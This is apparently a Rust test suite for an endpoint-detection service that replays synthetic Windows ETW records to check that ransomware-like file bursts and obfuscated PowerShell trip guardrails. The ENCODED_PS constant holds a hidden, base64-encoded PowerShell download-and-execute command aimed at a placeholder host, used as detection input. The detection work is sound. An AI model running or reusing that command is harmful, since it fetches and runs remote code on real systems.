//! Offline replay of packed Kernel-File, TCPIP, DNS-Client, PowerShell and
//! Kernel-Process records through dispatch, schema validation, the process
//! tree and deterministic guardrails.

use chrono::{DateTime, Duration, Utc};
use common::{EventType, ProcessInfo, TelemetryEvent};
use jsonschema::options;
use serde_json::Value;
use service::etw_collector::dispatch::{Context, Dispatcher, Error};
use service::etw_collector::{
    GUID_DNS_CLIENT, GUID_KERNEL_FILE, GUID_KERNEL_PROCESS, GUID_POWERSHELL, GUID_TCPIP,
};
use service::guardrails::{evaluate, GuardrailObservation, GuardrailRule};
use service::{ingest_event, BaselineStore, ProcessTreeGraph};
use uuid::Uuid;

const TIME: u64 = 133_485_408_000_000_001;

fn guid(value: &str) -> Uuid {
    Uuid::parse_str(value).unwrap()
}

fn validator() -> jsonschema::Validator {
    let schema: Value = serde_json::from_str(include_str!(
        "../../../../schemas/telemetry_event.schema.json"
    ))
    .unwrap();
    options()
        .should_validate_formats(true)
        .build(&schema)
        .unwrap()
}

fn assert_schema(event: &TelemetryEvent) {
    let value = serde_json::to_value(event).unwrap();
    assert!(validator().is_valid(&value), "schema rejected {value}");
    let round: TelemetryEvent = serde_json::from_value(value).unwrap();
    assert_eq!(round.event_type, event.event_type);
}

fn process(pid: u32, ppid: u32, name: &str, path: &str, cmdline: Option<&str>) -> ProcessInfo {
    ProcessInfo {
        pid,
        ppid,
        image_name: name.into(),
        image_path: path.into(),
        command_line: cmdline.map(ToString::to_string),
        sha256: None,
        is_signed: false,
        signer_name: None,
        integrity_level: None,
        lineage: Vec::new(),
    }
}

fn wide(data: &mut Vec<u8>, text: &str) {
    data.extend(text.encode_utf16().chain([0]).flat_map(u16::to_le_bytes));
}

fn kernel_start(pid: u32, parent: u32, path: &str) -> Vec<u8> {
    kernel_start_at(pid, parent, path, TIME)
}

fn kernel_start_at(pid: u32, parent: u32, path: &str, created: u64) -> Vec<u8> {
    let mut data = pid.to_le_bytes().to_vec();
    data.extend(created.to_le_bytes());
    data.extend(parent.to_le_bytes());
    data.extend(1u32.to_le_bytes());
    wide(&mut data, path);
    data
}

fn file_create(path: &str) -> Vec<u8> {
    let mut data = 0x11u64.to_le_bytes().to_vec();
    data.extend(0x33u64.to_le_bytes());
    data.extend(7u32.to_le_bytes());
    data.extend([0; 12]);
    wide(&mut data, path);
    data
}

fn file_write() -> Vec<u8> {
    let mut data = 0u64.to_le_bytes().to_vec();
    data.extend(0x11u64.to_le_bytes());
    data.extend(0x33u64.to_le_bytes());
    data.extend(0x44u64.to_le_bytes());
    data.extend(7u32.to_le_bytes());
    data.extend(4096u32.to_le_bytes());
    data.extend(0u32.to_le_bytes());
    data.extend(0u32.to_le_bytes());
    data
}

fn file_rename(path: &str) -> Vec<u8> {
    let mut data = 0x11u64.to_le_bytes().to_vec();
    data.extend(0x33u64.to_le_bytes());
    data.extend(0x44u64.to_le_bytes());
    data.extend(0x55u64.to_le_bytes());
    data.extend(7u32.to_le_bytes());
    data.extend(10u32.to_le_bytes());
    wide(&mut data, path);
    data
}

fn ipv4(ip: [u8; 4], port: u16) -> Vec<u8> {
    let mut addr = vec![0u8; 16];
    addr[0..2].copy_from_slice(&2u16.to_le_bytes());
    addr[2..4].copy_from_slice(&port.to_be_bytes());
    addr[4..8].copy_from_slice(&ip);
    addr
}

fn tcp_connect(tcb: u64, remote: &[u8]) -> Vec<u8> {
    let local = ipv4([10, 0, 0, 2], 50000);
    let mut data = tcb.to_le_bytes().to_vec();
    data.extend((local.len() as u32).to_le_bytes());
    data.extend(local);
    data.extend((remote.len() as u32).to_le_bytes());
    data.extend(remote);
    data.extend([0; 8]);
    data
}

fn tcp_send(tcb: u64, bytes: u32) -> Vec<u8> {
    let mut data = tcb.to_le_bytes().to_vec();
    data.extend([0; 12]);
    data.extend(bytes.to_le_bytes());
    data.extend([0; 32]);
    data
}

fn dns_query(name: &str, qtype: u32) -> Vec<u8> {
    let mut data = Vec::new();
    wide(&mut data, name);
    data.extend(qtype.to_le_bytes());
    data.extend(0u64.to_le_bytes());
    wide(&mut data, "");
    data.extend([0; 16]);
    data
}

fn powershell_4104(text: &str) -> Vec<u8> {
    let mut data = 1i32.to_le_bytes().to_vec();
    data.extend(1i32.to_le_bytes());
    wide(&mut data, text);
    wide(&mut data, "11111111-1111-1111-1111-111111111111");
    wide(&mut data, "");
    data
}

fn high_entropy_sample() -> Vec<u8> {
    (0..=255).cycle().take(4096).collect()
}

const ENCODED_PS: &str = "powershell.exe -NoP -W Hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AZQB4AGEAbQBwAGwAZQAuAHQAZQBzAHQALwBhACcAKQA=";

#[test]
fn delayed_parent_matches_ordered_tier1_inputs_at_window_boundaries() {
    use common::tier1_feature_index::CHILD_SPAWN_RATE_60S;
    use inference::{extract_features, FeatureWindow};

    let t = DateTime::<Utc>::from_timestamp(1_704_067_200, 100).unwrap();
    let parent = process(100, 4, "editor.exe", r"C:\Synthetic\editor.exe", None);
    let child = process(200, 100, "viewer.exe", r"C:\Synthetic\viewer.exe", None);
    let replay = |late: bool| {
        let mut graph = ProcessTreeGraph::new();
        let mut dispatcher = Dispatcher::new();
        let mut starts = [(&parent, 0), (&child, 2)];
        if late {
            starts.reverse();
        }
        for (info, seconds) in starts {
            let payload = kernel_start_at(
                info.pid,
                info.ppid,
                &info.image_path,
                TIME + seconds * 10_000_000,
            );
            let decoded = dispatcher
                .decode(guid(GUID_KERNEL_PROCESS), 1, 0, &payload)
                .unwrap();
            let event = dispatcher
                .normalize(
                    &mut graph,
                    decoded,
                    Context {
                        timestamp: t + Duration::seconds(seconds as i64),
                        process: info.clone(),
                        sample: None,
                    },
                )
                .unwrap();
            assert_schema(&event);
            // A late parent start must not include a future child in its snapshot.
            assert_eq!(event.metrics_window_60s.unwrap().child_processes_spawned, 0);
        }

        // Packed DNS records exercise the next scoreable event without a lookup.
        [(&child, 3, 0.0), (&parent, 62, 1.0), (&parent, 63, 0.0)].map(
            |(info, seconds, expected)| {
                let decoded = dispatcher
                    .decode(
                        guid(GUID_DNS_CLIENT),
                        3006,
                        0,
                        &dns_query("example.test", 1),
                    )
                    .unwrap();
                let event = dispatcher
                    .normalize(
                        &mut graph,
                        decoded,
                        Context {
                            timestamp: t + Duration::seconds(seconds),
                            process: info.clone(),
                            sample: None,
                        },
                    )
                    .unwrap();
                assert_schema(&event);
                if info.pid == child.pid {
                    assert_eq!(event.process.lineage, ["editor.exe", "viewer.exe"]);
                }
                let window: FeatureWindow =
                    serde_json::from_value(serde_json::to_value(event).unwrap()).unwrap();
                let features = extract_features(&window);
                assert_eq!(features[CHILD_SPAWN_RATE_60S], expected);
                features
            },
        )
    };
    assert_eq!(replay(false), replay(true));
}

#[test]
fn decoded_provider_events_validate_and_trip_guardrails() {
    let t0 = DateTime::<Utc>::from_timestamp(1_704_067_200, 100).unwrap();
    let mut dispatcher = Dispatcher::new();
    let mut graph = ProcessTreeGraph::new();
    let store = BaselineStore::open_in_memory().unwrap();

    let parent = dispatcher
        .decode(
            guid(GUID_KERNEL_PROCESS),
            1,
            0,
            &kernel_start(100, 4, r"C:\Synthetic\explorer.exe"),
        )
        .unwrap();
    let parent_event = dispatcher
        .normalize(
            &mut graph,
            parent,
            Context {
                timestamp: t0,
                process: process(
                    100,
                    4,
                    "explorer.exe",
                    r"C:\Synthetic\explorer.exe",
                    Some("explorer.exe"),
                ),
                sample: None,
            },
        )
        .unwrap();
    assert_eq!(parent_event.event_type, EventType::ProcessStart);
    assert_schema(&parent_event);

    let locker = dispatcher
        .decode(
            guid(GUID_KERNEL_PROCESS),
            1,
            0,
            &kernel_start(200, 100, r"C:\Users\Public\locker.exe"),
        )
        .unwrap();
    dispatcher
        .normalize(
            &mut graph,
            locker,
            Context {
                timestamp: t0,
                process: process(
                    200,
                    100,
                    "locker.exe",
                    r"C:\Users\Public\locker.exe",
                    Some("locker.exe"),
                ),
                sample: None,
            },
        )
        .unwrap();

    dispatcher
        .decode(
            guid(GUID_KERNEL_FILE),
            12,
            1,
            &file_create(r"C:\Users\Public\doc.locked"),
        )
        .unwrap();

    let sample = high_entropy_sample();
    assert!(service::etw_collector::kernel_file::written_entropy(&sample) > 7.2);
    let mut last_file = None;
    for i in 0..51 {
        dispatcher
            .decode(
                guid(GUID_KERNEL_FILE),
                12,
                1,
                &file_create(&format!(r"C:\Users\Public\doc{i}.txt")),
            )
            .unwrap();
        let decoded = dispatcher
            .decode(guid(GUID_KERNEL_FILE), 16, 1, &file_write())
            .unwrap();
        let event = dispatcher
            .normalize(
                &mut graph,
                decoded,
                Context {
                    timestamp: t0 + Duration::milliseconds(i * 20),
                    process: process(
                        200,
                        100,
                        "locker.exe",
                        r"C:\Users\Public\locker.exe",
                        Some("locker.exe"),
                    ),
                    sample: Some(&sample),
                },
            )
            .unwrap();
        assert_eq!(event.event_type, EventType::FileWriteBurst);
        assert_schema(&event);
        last_file = Some(event);
    }
    let rename = dispatcher
        .decode(
            guid(GUID_KERNEL_FILE),
            27,
            1,
            &file_rename(r"C:\Users\Public\doc.locked"),
        )
        .unwrap();
    dispatcher
        .normalize(
            &mut graph,
            rename,
            Context {
                timestamp: t0 + Duration::milliseconds(1100),
                process: process(
                    200,
                    100,
                    "locker.exe",
                    r"C:\Users\Public\locker.exe",
                    Some("locker.exe"),
                ),
                sample: None,
            },
        )
        .unwrap();

    let file_event = last_file.unwrap();
    let at = file_event.timestamp_utc;
    let (parent_name, mutations, entropy) = graph.guardrail_context(200, 100, at);
    assert!(mutations > 50, "mutations={mutations}");
    assert!(entropy > 7.2, "entropy={entropy}");
    let decision = ingest_event(
        &store,
        &file_event,
        parent_name,
        mutations,
        entropy,
        false,
        at,
    )
    .unwrap();
    assert!(decision
        .hits
        .iter()
        .any(|hit| hit.rule == GuardrailRule::RansomwareFastPath));
    assert!(decision.fast_path_override);

    let shell = dispatcher
        .decode(
            guid(GUID_KERNEL_PROCESS),
            1,
            0,
            &kernel_start(
                300,
                100,
                r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            ),
        )
        .unwrap();
    dispatcher
        .normalize(
            &mut graph,
            shell,
            Context {
                timestamp: t0 + Duration::seconds(2),
                process: process(
                    300,
                    100,
                    "powershell.exe",
                    r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                    Some(ENCODED_PS),
                ),
                sample: None,
            },
        )
        .unwrap();
    let ps = dispatcher
        .decode(guid(GUID_POWERSHELL), 4104, 1, &powershell_4104(ENCODED_PS))
        .unwrap();
    let ps_event = dispatcher
        .normalize(
            &mut graph,
            ps,
            Context {
                timestamp: t0 + Duration::seconds(2),
                process: process(
                    300,
                    100,
                    "powershell.exe",
                    r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                    Some(ENCODED_PS),
                ),
                sample: None,
            },
        )
        .unwrap();
    assert_eq!(ps_event.event_type, EventType::PowershellScriptBlock);
    assert!(ps_event
        .script_detail
        .as_ref()
        .and_then(|detail| detail.script_snippet_truncated.as_ref())
        .is_some_and(|snippet| snippet.contains("-enc")));
    assert_schema(&ps_event);
    let (parent_name, mutations, entropy) =
        graph.guardrail_context(300, 100, ps_event.timestamp_utc);
    let ps_decision = evaluate(
        &GuardrailObservation {
            process: ps_event.process.clone(),
            parent_image_name: parent_name,
            mutation_count_3s: mutations,
            avg_entropy_3s: entropy,
            opened_lsass_handle: false,
        },
        false,
    );
    assert!(ps_decision
        .hits
        .iter()
        .any(|hit| hit.rule == GuardrailRule::EncodedPowershellEntropy));

    let connect = dispatcher
        .decode(
            guid(GUID_TCPIP),
            1002,
            0,
            &tcp_connect(0xABC, &ipv4([203, 0, 113, 10], 443)),
        )
        .unwrap();
    let connect_event = dispatcher
        .normalize(
            &mut graph,
            connect,
            Context {
                timestamp: t0 + Duration::seconds(3),
                process: process(
                    300,
                    100,
                    "powershell.exe",
                    r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                    Some(ENCODED_PS),
                ),
                sample: None,
            },
        )
        .unwrap();
    assert_eq!(connect_event.event_type, EventType::NetworkConnect);
    assert_eq!(
        connect_event
            .network_detail
            .as_ref()
            .and_then(|detail| detail.remote_ip.as_deref()),
        Some("203.0.113.10")
    );
    assert_schema(&connect_event);

    let send = dispatcher
        .decode(guid(GUID_TCPIP), 1073, 0, &tcp_send(0xABC, 1280))
        .unwrap();
    let context = || Context {
        timestamp: connect_event.timestamp_utc,
        process: connect_event.process.clone(),
        sample: None,
    };
    let completion = |status: u32| {
        let mut completion = Vec::new();
        for addr in [ipv4([10, 0, 0, 2], 50000), ipv4([203, 0, 113, 10], 443)] {
            completion.extend((addr.len() as u32).to_le_bytes());
            completion.extend(addr);
        }
        completion.extend(status.to_le_bytes());
        completion.extend(300u32.to_le_bytes());
        completion.extend(0u32.to_le_bytes()); // compartment
        completion.extend(0xABCu64.to_le_bytes());
        completion.extend(77u64.to_le_bytes()); // process sequence
        completion
    };
    // Neither a missing completion nor a failed one can attribute bytes.
    assert_eq!(
        dispatcher
            .normalize(&mut graph, send.clone(), context())
            .unwrap_err(),
        Error::Unresolved
    );
    assert!(dispatcher
        .decode(guid(GUID_TCPIP), 1033, 1, &completion(1))
        .is_err());
    assert_eq!(
        dispatcher
            .normalize(&mut graph, send.clone(), context())
            .unwrap_err(),
        Error::Unresolved
    );
    let confirmed = dispatcher
        .decode(guid(GUID_TCPIP), 1033, 1, &completion(0))
        .unwrap();
    let event = dispatcher
        .normalize(&mut graph, confirmed, context())
        .unwrap();
    assert_schema(&event);
    assert_eq!(event.metrics_window_60s.unwrap().outbound_bytes_total, 0);
    let send_event = dispatcher.normalize(&mut graph, send, context()).unwrap();
    assert_eq!(
        send_event
            .metrics_window_60s
            .as_ref()
            .map(|metrics| metrics.outbound_bytes_total),
        Some(1280)
    );
    assert_schema(&send_event);

    let record = dispatcher
        .decode(guid(GUID_TCPIP), 1043, 1, &completion(0))
        .unwrap();
    let closed = dispatcher
        .normalize(
            &mut graph,
            record,
            Context {
                timestamp: send_event.timestamp_utc,
                process: send_event.process.clone(),
                sample: None,
            },
        )
        .unwrap();
    assert_eq!(closed.event_type, EventType::NetworkDisconnect);
    assert_eq!(
        closed.network_detail.as_ref().unwrap().remote_port,
        Some(443)
    );
    assert_eq!(
        closed
            .metrics_window_60s
            .as_ref()
            .unwrap()
            .outbound_bytes_total,
        1280
    );
    assert_schema(&closed);

    let dns = dispatcher
        .decode(
            guid(GUID_DNS_CLIENT),
            3006,
            0,
            &dns_query(" Example.TEST. ", 1),
        )
        .unwrap();
    let dns_event = dispatcher
        .normalize(
            &mut graph,
            dns,
            Context {
                timestamp: t0 + Duration::seconds(3),
                process: process(
                    300,
                    100,
                    "powershell.exe",
                    r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                    Some(ENCODED_PS),
                ),
                sample: None,
            },
        )
        .unwrap();
    assert_eq!(dns_event.event_type, EventType::DnsQuery);
    assert_eq!(
        dns_event
            .network_detail
            .as_ref()
            .and_then(|detail| detail.dns_domain.as_deref()),
        Some("example.test")
    );
    assert_schema(&dns_event);

    assert_eq!(dispatcher.counts().unknown_provider, 0);
    assert!(dispatcher.counts().decoded >= 58);
}

#[test]
fn unknown_provider_and_truncated_records_fail_closed() {
    let mut dispatcher = Dispatcher::new();
    assert!(dispatcher
        .decode(Uuid::nil(), 12, 1, &file_write())
        .is_err());
    assert!(dispatcher
        .decode(guid(GUID_KERNEL_FILE), 16, 1, &[1, 2, 3])
        .is_err());
    assert!(dispatcher
        .decode(guid(GUID_TCPIP), 1002, 0, &[0; 4])
        .is_err());
    assert!(dispatcher
        .decode(guid(GUID_DNS_CLIENT), 3008, 0, &[])
        .is_err());
    assert!(dispatcher
        .decode(guid(GUID_POWERSHELL), 4104, 1, &[0; 3])
        .is_err());
    let counts = dispatcher.counts();
    assert_eq!(counts.unknown_provider, 1);
    assert_eq!(counts.malformed, 4);
    assert_eq!(counts.decoded, 0);
}

#[test]
fn low_entropy_writes_do_not_trip_ransomware_fast_path() {
    let t0 = DateTime::<Utc>::from_timestamp(1_704_067_200, 100).unwrap();
    let mut dispatcher = Dispatcher::new();
    let mut graph = ProcessTreeGraph::new();
    let start = dispatcher
        .decode(
            guid(GUID_KERNEL_PROCESS),
            1,
            0,
            &kernel_start(9, 1, r"C:\Synthetic\writer.exe"),
        )
        .unwrap();
    dispatcher
        .normalize(
            &mut graph,
            start,
            Context {
                timestamp: t0,
                process: process(9, 1, "writer.exe", r"C:\Synthetic\writer.exe", None),
                sample: None,
            },
        )
        .unwrap();
    let low = [0x41u8; 512];
    for i in 0..51 {
        dispatcher
            .decode(
                guid(GUID_KERNEL_FILE),
                12,
                1,
                &file_create(&format!(r"C:\Users\Public\doc{i}.txt")),
            )
            .unwrap();
        let decoded = dispatcher
            .decode(guid(GUID_KERNEL_FILE), 16, 1, &file_write())
            .unwrap();
        dispatcher
            .normalize(
                &mut graph,
                decoded,
                Context {
                    timestamp: t0 + Duration::milliseconds(i * 10),
                    process: process(9, 1, "writer.exe", r"C:\Synthetic\writer.exe", None),
                    sample: Some(&low),
                },
            )
            .unwrap();
    }
    let at = t0 + Duration::milliseconds(500);
    let (_parent, mutations, entropy) = graph.guardrail_context(9, 1, at);
    assert_eq!(graph.file_writes_in(9, at, Duration::seconds(3)).0, 51);
    assert_eq!((mutations, entropy), (0, 0.0));
    let decision = evaluate(
        &GuardrailObservation {
            process: process(9, 1, "writer.exe", r"C:\Synthetic\writer.exe", None),
            parent_image_name: None,
            mutation_count_3s: mutations,
            avg_entropy_3s: entropy,
            opened_lsass_handle: false,
        },
        false,
    );
    assert!(!decision
        .hits
        .iter()
        .any(|hit| hit.rule == GuardrailRule::RansomwareFastPath));
}
